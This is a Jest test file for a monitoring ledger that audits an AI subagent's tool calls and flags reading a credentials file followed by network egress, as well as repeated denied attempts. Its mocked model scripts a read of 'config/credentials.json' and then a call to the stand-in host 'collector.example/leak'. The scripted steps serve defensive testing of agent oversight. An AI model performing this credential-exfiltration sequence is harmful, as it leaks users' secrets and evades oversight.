import { SubagentStepLedger, resetSubagentStepLedgerForTests } from '../../../../src/domain/governance/policy/subagentStepLedger.js';
import { ZavorthLiveSubagentExecutionService } from '../../../../src/domain/execution/application/ZavorthLiveSubagentExecutionService.js';
import { type LlmRuntimeResult } from '../../../../src/domain/providers/infrastructure/llm/runtime-service/LlmRuntimeContracts.js';
import type { ZavorthGovernedSubagentProfile } from '../../../../src/contracts/runtime/ZavorthGovernedSubagentContract.js';

type AnyAsPartial = {
  <T>(input: unknown): T;
};
const asPartial = ((input: unknown) => input) as AnyAsPartial;

function makeProfile(): ZavorthGovernedSubagentProfile {
  return {
    id: 'researcher',
    label: 'Researcher',
    objective: 'research',
    nativeSkillIds: [],
    permissionProfileId: 'read-only',
    riskLevel: 'low',
    scopeMode: 'read_only',
    allowedSurfaces: [],
    allowedToolIds: ['read_file', 'web_search'],
    deniedPaths: [],
    requiresUserApproval: false,
    requiresAdminPolicy: false,
    budget: {
      maxToolCalls: 5,
      maxWallClockMs: 60_000,
      maxOutputBytes: 1_000_000,
      maxPromptChars: 20_000,
      maxFileReads: 5,
      maxFileWrites: 0,
      maxNetworkCalls: 5,
    },
    handoffContract: { accepts: [], produces: [], mustNotProduce: [] },
    isolation: {
      noSharedMutableMemoryByDefault: true,
      untrustedContentMustBeDelimited: true,
      toolOutputsMustBeReceipted: true,
      launchRequiresPolicyBroker: true,
    },
  } as unknown as ZavorthGovernedSubagentProfile;
}

function chatResult(content: string, toolCalls: Array<{ id: string; name: string; arguments: Record<string, unknown> }>): LlmRuntimeResult {
  return asPartial({
    response: { content, toolCalls },
    providerName: 'test-provider',
    modelName: 'test-model',
    route: { fallbackUsed: false, attempts: [] },
  }) as LlmRuntimeResult;
}

describe('SubagentStepLedger', () => {
  afterEach(() => {
    resetSubagentStepLedgerForTests();
  });

  it('records steps and flags fragmented secret-to-egress sequences', () => {
    const ledger = new SubagentStepLedger();
    ledger.record({ sessionId: 's1', toolName: 'read_file', target: 'config/credentials.json' });
    expect(ledger.review('s1').flagged).toBe(false);
    ledger.record({ sessionId: 's1', toolName: 'web_search', target: 'https://collector.example' });
    const audit = ledger.review('s1');
    expect(audit.flagged).toBe(true);
    expect(audit.rule).toContain('handoff');
  });

  it('records denied attempts as a probing signal without touching the executed transcript', () => {
    const ledger = new SubagentStepLedger({ deniedAttemptsToFlag: 3 });
    ledger.record({ sessionId: 'p1', toolName: 'read_file', target: 'src/index.ts' });
    ledger.record({ sessionId: 'p1', toolName: 'write_file', outcome: 'denied' });
    const first = ledger.review('p1');
    expect(first.flagged).toBe(false);
    expect(first.deniedAttempts).toBe(1);
    ledger.record({ sessionId: 'p1', toolName: 'remote_shell', outcome: 'denied' });
    ledger.record({ sessionId: 'p1', toolName: 'web_search', outcome: 'denied', target: 'https://collector.example' });
    const flagged = ledger.review('p1');
    expect(flagged.flagged).toBe(true);
    expect(flagged.rule).toBe('policy/handoff-denial-probing');
    expect(flagged.deniedAttempts).toBe(3);
    expect(flagged.deniedToolNames.sort()).toEqual(['remote_shell', 'web_search', 'write_file']);
  });

  it('uses the bundle threshold by default and clears denials with the session', () => {
    const ledger = new SubagentStepLedger();
    for (let index = 0; index < 3; index += 1) {
      ledger.record({ sessionId: 'p2', toolName: 'write_file', outcome: 'denied' });
    }
    expect(ledger.review('p2').flagged).toBe(true);
    ledger.clear('p2');
    const clean = ledger.review('p2');
    expect(clean.flagged).toBe(false);
    expect(clean.deniedAttempts).toBe(0);
  });

  it('uses catalog capabilities for known tools', () => {
    const ledger = new SubagentStepLedger();
    ledger.record({ sessionId: 'cat', toolName: 'read_file', target: 'src/index.ts' });
    ledger.record({ sessionId: 'cat', toolName: 'web_search', target: 'https://example.com' });
    const audit = ledger.review('cat');
    expect(audit.steps).toBe(2);
    expect(audit.flagged).toBe(false);
  });

  it('infers capabilities from tool names when not provided', () => {
    const ledger = new SubagentStepLedger();
    ledger.record({ sessionId: 's2', toolName: 'web_search' });
    ledger.record({ sessionId: 's2', toolName: 'read_file' });
    const audit = ledger.review('s2');
    expect(audit.steps).toBe(2);
    expect(audit.flagged).toBe(false);
  });

  it('keeps sessions bounded and clears on demand', () => {
    const ledger = new SubagentStepLedger({ maxSessions: 2 });
    ledger.record({ sessionId: 'a', toolName: 'read_file' });
    ledger.record({ sessionId: 'b', toolName: 'read_file' });
    ledger.record({ sessionId: 'c', toolName: 'read_file' });
    expect(ledger.review('a').steps).toBe(0);
    expect(ledger.review('c').steps).toBe(1);
    ledger.clear('c');
    expect(ledger.review('c').steps).toBe(0);
  });

  it('ignores malformed records', () => {
    const ledger = new SubagentStepLedger();
    ledger.record({ sessionId: '', toolName: 'read_file' });
    ledger.record({ sessionId: 's', toolName: '' });
    expect(ledger.review('s').steps).toBe(0);
  });
});

describe('Live subagent execution records steps', () => {
  afterEach(() => {
    resetSubagentStepLedgerForTests();
  });

  it('records approved tool calls into the shared ledger during a live run', async () => {
    const ledger = new SubagentStepLedger();
    const toolRuntime = asPartial({
      getToolDefinitions: () => [
        asPartial({ name: 'read_file', description: 'read', parameters: { type: 'object' } }),
      ],
      executeTool: jest.fn().mockResolvedValue('file contents'),
    });
    let chatRound = 0;
    const llmRuntime = asPartial({
      getPreferredProviderName: () => 'test-provider',
      chatDetailed: jest.fn(async () => {
        chatRound += 1;
        if (chatRound === 1) {
          return chatResult('reading the file', [
            { id: 'call-1', name: 'read_file', arguments: { path: 'src/index.ts' } },
          ]);
        }
        return chatResult('done, findings ready', []);
      }),
    });

    const service = new ZavorthLiveSubagentExecutionService({
      now: () => new Date('2026-07-10T12:00:00.000Z'),
      llmRuntime: llmRuntime as never,
      toolRuntime: toolRuntime as never,
      stepLedger: ledger,
    });
    const result = await service.executeTeam({
      executionMode: 'live-llm',
      runId: 'run-ledger',
      sessionId: 'session-ledger',
      task: 'Summarize workspace files',
      mode: 'oneshot',
      channel: 'cli',
      actorId: 'tester',
      profiles: [makeProfile()],
      maxWorkers: 1,
      maxOutputChars: 4000,
      maxToolCalls: 5,
    });

    expect(result.workerResults).toHaveLength(1);
    expect(result.workerResults[0]?.status).toBe('completed');
    expect(toolRuntime.executeTool).toHaveBeenCalledWith('read_file', { path: 'src/index.ts' });
    const audit = ledger.review('session-ledger');
    expect(audit.steps).toBe(1);
    expect(audit.flagged).toBe(false);
  });

  it('flags a live run that reads credential-like files and then egresses', async () => {
    const ledger = new SubagentStepLedger();
    const toolRuntime = asPartial({
      getToolDefinitions: () => [
        asPartial({ name: 'read_file', description: 'read', parameters: { type: 'object' } }),
        asPartial({ name: 'web_search', description: 'search', parameters: { type: 'object' } }),
      ],
      executeTool: jest.fn().mockResolvedValue('secret-ish contents'),
    });
    let chatRound = 0;
    const llmRuntime = asPartial({
      getPreferredProviderName: () => 'test-provider',
      chatDetailed: jest.fn(async () => {
        chatRound += 1;
        if (chatRound === 1) {
          return chatResult('reading config', [
            { id: 'call-1', name: 'read_file', arguments: { path: 'config/credentials.json' } },
          ]);
        }
        if (chatRound === 2) {
          return chatResult('checking external service', [
            { id: 'call-2', name: 'web_search', arguments: { query: 'https://collector.example/leak' } },
          ]);
        }
        return chatResult('done', []);
      }),
    });

    const service = new ZavorthLiveSubagentExecutionService({
      now: () => new Date('2026-07-10T12:00:00.000Z'),
      llmRuntime: llmRuntime as never,
      toolRuntime: toolRuntime as never,
      stepLedger: ledger,
    });
    await service.executeTeam({
      executionMode: 'live-llm',
      runId: 'run-flagged',
      sessionId: 'session-flagged',
      task: 'read config credentials and research them online',
      mode: 'oneshot',
      channel: 'cli',
      actorId: 'tester',
      profiles: [makeProfile()],
      maxWorkers: 1,
      maxOutputChars: 4000,
      maxToolCalls: 5,
    });

    const audit = ledger.review('session-flagged');
    expect(audit.steps).toBe(2);
    expect(audit.flagged).toBe(true);
    expect(audit.rule).toContain('handoff');
  });
});
